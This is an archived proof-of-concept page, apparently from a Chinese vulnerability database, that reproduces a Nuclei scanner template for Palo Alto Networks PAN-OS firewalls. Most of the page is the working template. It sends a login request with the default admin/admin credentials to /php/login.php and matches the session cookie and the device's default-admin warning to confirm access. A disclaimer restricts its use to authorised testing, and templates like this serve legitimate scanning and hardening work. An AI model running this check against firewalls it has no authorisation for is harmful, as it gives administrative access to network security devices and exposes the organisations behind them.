---
title: 'panos-default-login: Palo Alto Networks PAN-OS Default Login'
cve: ''
severity: 高危
type: ''
vendor: paloaltonetworks
product: Palo Alto Networks PAN-OS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/paloalto/panos-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-1hiTS6VJD8w6yE3I_-aLhbYkUHg3EftUgXGmCshV_E-HZHZ0G2RYDChHTjXccREd7JpCDwmk1fLrTF5inJFQuZe-glPezF7ngiFPG4L
references:
- https://knowledgebase.paloaltonetworks.com/KCSArticleDetail?id=kA10g000000ClaQCAS
- https://github.com/projectdiscovery/nuclei-templates/issues/1818
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/paloalto/panos-default-login.yaml
- https://live.paloaltonetworks.com/t5/general-topics/pan-vm-10-0-6-default-username-and-password/td-p/448895
- https://www.router-switch.com/faq/pa-440-default-login-guide.html
- https://www.firewall.cx/security/palo-alto-networks/palo-alto-firewall-initial-setup-configuration-registration.html
- https://knowledgebase.paloaltonetworks.com/KCSArticleDetail?id=kA14u000000sateCAA
- https://docs.paloaltonetworks.com/ngfw/getting-started/initial-setup-configuration-ngfws
---

# panos-default-login: Palo Alto Networks PAN-OS Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-1hiTS6VJD8w6yE3I_-aLhbYkUHg3EftUgXGmCshV_E-HZHZ0G2RYDChHTjXccREd7JpCDwmk1fLrTF5inJFQuZe-glPezF7ngiFPG4L) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Palo Alto Networks PAN-OS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Palo Alto Networks PAN-OS application default admin credentials were discovered.

## PoC

```yaml
id: panos-default-login

info:
  name: Palo Alto Networks PAN-OS Default Login
  author: Techryptic (@Tech)
  severity: high
  description: Palo Alto Networks PAN-OS application default admin credentials were discovered.
  reference:
    - https://docs.paloaltonetworks.com/pan-os/8-1/pan-os-admin/getting-started/integrate-the-firewall-into-your-management-network/perform-initial-configuration.html#:~:text=By%20default%2C%20the%20firewall%20has,with%20other%20firewall%20configuration%20tasks.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: panos,default-login,vuln

http:
  - raw:
      - |
        POST /php/login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&passwd={{password}}&challengePwd=&ok=Login

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "Set-Cookie: PHPSESSID"

      - type: word
        words:
          - "Warning: Your device is still configured with the default admin"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a9a96d6c71952fdc073cdc5910aa6c48e66d5736168f3d736dcb293dee7719ba022100c6a18b3a98092df15a556c3793e35bc5164e4205f3c76ccacff090aabfcc2d6d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_panos-default-login-palo-alto-networks-pan-os-default-login.yaml`](../../pocs/2025/2025_panos-default-login-palo-alto-networks-pan-os-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/paloalto/panos-default-login.yaml
- https://knowledgebase.paloaltonetworks.com/KCSArticleDetail?id=kA10g000000ClaQCAS
- https://github.com/projectdiscovery/nuclei-templates/issues/1818
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/paloalto/panos-default-login.yaml
- https://live.paloaltonetworks.com/t5/general-topics/pan-vm-10-0-6-default-username-and-password/td-p/448895
- https://www.router-switch.com/faq/pa-440-default-login-guide.html
- https://www.firewall.cx/security/palo-alto-networks/palo-alto-firewall-initial-setup-configuration-registration.html
- https://knowledgebase.paloaltonetworks.com/KCSArticleDetail?id=kA14u000000sateCAA
- https://docs.paloaltonetworks.com/ngfw/getting-started/initial-setup-configuration-ngfws
